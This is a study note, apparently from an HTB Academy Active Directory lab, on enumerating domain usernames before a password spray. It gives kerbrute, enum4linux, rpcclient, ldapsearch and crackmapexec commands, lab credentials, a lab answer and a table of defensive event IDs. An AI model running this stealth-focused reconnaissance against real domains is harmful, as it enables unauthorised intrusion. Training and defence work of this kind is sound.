# Password Spraying User Enumeration — Active Directory Reconnaissance
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** Preparing for a password spraying campaign and needing a highly accurate, validated list of domain usernames without triggering account lockouts or massive defensive alerts.
>
> **FLOW:** SELECT METHOD (Unauthenticated vs. Credentialed) → ENUMERATE USERS → FILTER/CLEAN LIST → VERIFY COUNT → PREPARE FOR SPRAY
>
> **PRIMARY CHECKS:** `kerbrute userenum` → `enum4linux -U` → `crackmapexec smb --users` → `badpwdcount`
>
> **GOAL:** Build a comprehensive, clean target user list by leveraging SMB, LDAP, or Kerberos enumeration techniques while strictly respecting account lockout policies and minimizing forensic footprint.

---

## 🎯 OBJECTIVE

Establish the critical foundation for successful password spraying: a validated, accurate list of domain usernames. This phase prioritizes stealth and efficiency, utilizing methods that either generate minimal logs (Kerbrute) or provide crucial context like `badpwdcount` (CrackMapExec) to ensure subsequent spraying attempts do not inadvertently lock out high-value accounts or trigger Denial of Service (DoS) conditions.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Fast, stealthy Kerberos enumeration (Recommended)
kerbrute userenum -d inlanefreight.local --dc 172.16.5.5 /opt/jsmith.txt -o valid_users.txt

# Credentialed enumeration with lockout context
crackmapexec smb 172.16.5.5 -u htb-student -p 'Academy_student_AD!' --users
```

## Manual

### Unauthenticated SMB NULL Session
```bash
# Extract clean username list via enum4linux
enum4linux -U 172.16.5.5 | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]"

# Interactive rpcclient enumeration
rpcclient -U "" -N 172.16.5.5
rpcclient $> enumdomusers
```

### Anonymous LDAP Bind
```bash
# Modern ldapsearch syntax
ldapsearch -H ldap://172.16.5.5 -x -b "DC=INLANEFREIGHT,DC=LOCAL" -s sub "(&(objectclass=user))" | grep sAMAccountName: | cut -f2 -d" "

# User-friendly windapsearch
./windapsearch.py --dc-ip 172.16.5.5 -u "" -U
```

> [!CHECK]  
> **Method Selection Criteria:**
> - **Kerbrute:** Fastest, stealthiest (only generates Event ID 4768), no lockout risk. Best for large-scale unauthenticated enumeration.
> - **SMB NULL/LDAP Anonymous:** Medium speed, relies on legacy misconfigurations (NULL sessions or anonymous LDAP binds).
> - **Credentialed (CME):** Slower but provides critical `badpwdcount` and `baddpwdtime` data to actively avoid near-lockout accounts.

---

# 🧭 02 — DECISION TREE

```text
                     NEED VALID USER LIST
                          │
                          ▼
                 Do you have valid domain credentials?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Use CrackMapExec  Is anonymous LDAP/SMB
              (--users) for     enabled?
              badpwdcount data      │           │
                    │              YES          NO
                    │               │           │
                    ▼               ▼           ▼
              Filter out accounts  Use enum4linux  Use Kerbrute
              with high badpwdcount  / ldapsearch  (Fastest/Stealthiest)
                    │               │           │
                    └───────┬───────┴─────┬─────┘
                            ▼
                      Clean & Format Output
                      (Remove $, guests, krbtgt)
                            │
                            ▼
                      Ready for Password Spray
```

---

# 💥 03 — ENUMERATION TECHNIQUES

## Vector 1 — Kerbrute (The Gold Standard)

> [!WHEN]  
> You need to enumerate tens of thousands of usernames rapidly and stealthily from an unauthenticated standpoint. Kerbrute exploits the fact that username enumeration via Kerberos Pre-Authentication does not count toward account lockout thresholds.

### EXECUTE
```bash
# Basic enumeration
kerbrute userenum -d inlanefreight.local --dc 172.16.5.5 /opt/jsmith.txt

# Save results and enable verbose output
kerbrute userenum -d inlanefreight.local --dc 172.16.5.5 /opt/jsmith.txt -o valid_users.txt -v
```

### EXPECTED OUTPUT
```text
2022/02/17 22:16:11 >  [+] VALID USERNAME:  jjones@inlanefreight.local
2022/02/17 22:16:11 >  [+] VALID USERNAME:  njohnson@inlanefreight.local
...
2022/02/17 22:16:23 >  Done! Tested 48705 usernames (56 valid) in 12.315 seconds
```

---

## Vector 2 — SMB NULL Session & RPC

> [!WHEN]  
> Kerbrute is unavailable, or you want to cross-reference results using legacy SMB protocols (requires the target to allow NULL sessions).

### EXECUTE
```bash
# One-liner extraction
enum4linux -U 172.16.5.5 | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]" > smb_users.txt

# Interactive RPC
rpcclient -U "" -N 172.16.5.5
rpcclient $> enumdomusers
```

---

## Vector 3 — Credentialed Enumeration (Context-Rich)

> [!WHEN]  
> You already have a low-privileged foothold and need to know exactly which accounts are close to being locked out before spraying.

### EXECUTE
```bash
crackmapexec smb 172.16.5.5 -u htb-student -p 'Academy_student_AD!' --users
```

### ANALYZE OUTPUT
```text
SMB  172.16.5.5  445  ACADEMY-EA-DC01  INLANEFREIGHT.LOCAL\avazquez  badpwdcount: 20 baddpwdtime: 2022-02-17 22:59:22
```
> [!WARNING]  
> **Action:** Immediately remove `avazquez` from your spray list, as they are at or near the lockout threshold (typically 3-5 attempts).

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question
*"Enumerate valid usernames using Kerbrute and the wordlist located at `/opt/jsmith.txt` on the ATTACK01 host. How many valid usernames can we enumerate with just this wordlist from an unauthenticated standpoint?"*

### EXECUTE
```bash
# 1. Connect to Attack Host
ssh htb-student@10.129.54.201  # Password: HTB_@cademy_stdnt!

# 2. Verify Wordlist
wc -l /opt/jsmith.txt  # Should show 48705 lines

# 3. Run Kerbrute
kerbrute userenum -d inlanefreight.local --dc 172.16.5.5 /opt/jsmith.txt -o valid_users.txt

# 4. Count Valid Users
grep "VALID USERNAME" valid_users.txt | wc -l
```

> [!SUCCESS]  
> **Lab Answer:** `56` valid usernames.

---

# 🧹 05 — CLEANUP & LIST PREPARATION

> [!WARNING]  
> Raw enumeration output often contains machine accounts (`$`), built-in accounts (`guest`, `krbtgt`), or formatting artifacts. Clean the list before spraying to reduce noise and avoid wasting attempts.

### LIST SANITIZATION
```bash
# 1. Extract clean usernames from Kerbrute output
grep "VALID USERNAME" valid_users.txt | awk '{print $4}' | cut -d'@' -f1 > clean_usernames.txt

# 2. Remove machine accounts and known built-ins
grep -v '\$$' clean_usernames.txt | grep -v -i -E '^(guest|krbtgt|administrator)$' > final_spray_list.txt

# 3. Verify final count
wc -l final_spray_list.txt

# 4. Organize for reporting
mkdir -p user_lists
cp final_spray_list.txt user_lists/kerbrute_$(date +%Y%m%d_%H%M%S).txt
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
USER ENUMERATION WORKFLOW
│
├── 1. ASSESS ACCESS
│    ├── Unauthenticated → Kerbrute (Preferred) or enum4linux/ldapsearch
│    └── Credentialed → CrackMapExec --users (for badpwdcount context)
│
├── 2. EXECUTE ENUMERATION
│    └── Run tool against DC, save raw output
│
├── 3. SANITIZE LIST
│    ├── Extract usernames (awk/cut)
│    ├── Remove machine accounts ($) and built-ins
│    └── Filter out accounts with high badpwdcount (if credentialed)
│
├── 4. VERIFY COUNT
│    └── wc -l final_spray_list.txt
│
└── 5. PROCEED TO SPRAY
     └── Use clean list with DomainPasswordSpray or Kerbrute passwordspray
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Kerbrute Enum** | `kerbrute userenum -d domain.local --dc DC_IP wordlist.txt -o output.txt` |
| **enum4linux Extract** | `enum4linux -U DC_IP \| grep "user:" \| cut -f2 -d"[" \| cut -f1 -d"]"` |
| **LDAP Anonymous** | `ldapsearch -H ldap://DC_IP -x -b "DC=domain,DC=local" -s sub "(&(objectclass=user))"` |
| **CME Credentialed** | `crackmapexec smb DC_IP -u user -p pass --users` |
| **Count Valid Users** | `grep "VALID USERNAME" output.txt \| wc -l` |
| **Clean User List** | `grep "VALID USERNAME" output.txt \| awk '{print $4}' \| cut -d'@' -f1 > clean.txt` |
| **Remove Machine Accts** | `grep -v '\$$' clean.txt > final_list.txt` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Enumeration Method | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **Kerbrute** | **Event ID 4768**: High volume of Kerberos TGT requests with "Pre-Auth failed" or "Unknown User" from a single source IP. | Monitor for spikes in 4768. Implement rate limiting on the KDC. |
| **SMB NULL Session** | **Event ID 4624/4625**: Anonymous logon attempts. | Disable NULL sessions and restrict anonymous SID/Name translation via Group Policy. |
| **LDAP Anonymous** | **Event ID 4624**: Type 3 logon with anonymous user. | Disable anonymous LDAP binds in Active Directory Domain Services settings. |
| **Credentialed Enum** | Normal authentication events, but high volume of `--users` queries. | Monitor for unusual enumeration tool execution (e.g., CME, BloodHound) via EDR. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "usernames are public."**
> 
> The vulnerability is **the combination of predictable username formats, weak password hygiene, and the attacker's ability to safely validate those usernames at scale without triggering defensive lockout mechanisms.**

> [!TLDR]  
> **1. Choose stealthiest method (Kerbrute) → 2. Enumerate against DC → 3. Sanitize list (remove `$`, `guest`, `krbtgt`) → 4. Cross-reference `badpwdcount` if credentialed → 5. Proceed to spray.**

> [!WARNING]  
> **Never spray a raw, unfiltered enumeration list.** Machine accounts (`$`) and built-in accounts (`krbtgt`, `guest`) will waste spray attempts and may trigger alerts. Always clean your list using `grep` and `awk` before initiating any password spraying campaign. Respect the lockout policy above all else.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

